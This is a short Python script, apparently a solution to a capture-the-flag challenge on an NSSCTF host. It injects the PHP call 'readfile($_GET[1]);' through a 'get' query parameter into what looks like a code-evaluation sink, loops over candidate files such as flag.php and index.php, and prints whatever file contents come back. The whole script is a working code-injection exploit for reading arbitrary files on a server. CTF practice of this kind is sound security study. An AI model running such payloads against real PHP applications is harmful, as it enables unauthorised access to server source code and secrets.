import requests

url = "http://node5.anna.nssctf.cn:27183/F1l1l1l1l1lag.php"

# 使用 readfile 直接读取文件内容
files = ['flag.php', 'F1l1l1l1l1lag.php', 'f14g.php', 'index.php']

for file in files:
    print(f"[*] readfile({file})")
    r = requests.get(url, params={
        'get': 'readfile($_GET[1]);',
        '1': file
    })
    # readfile 的输出会在 highlight_file 之后
    if 'This is too long' not in r.text:
        # 提取源代码之后的内容
        parts = r.text.split('</code>')
        if len(parts) > 1:
            content = parts[1]
            # 移除 HTML 标签
            import re
            content = re.sub(r'<[^>]+>', '', content)
            if content.strip():
                print(f"内容:\n{content[:1000]}")
                if 'flag' in content.lower():
                    print("\n>>> FLAG FOUND <<<")
                    break
    print()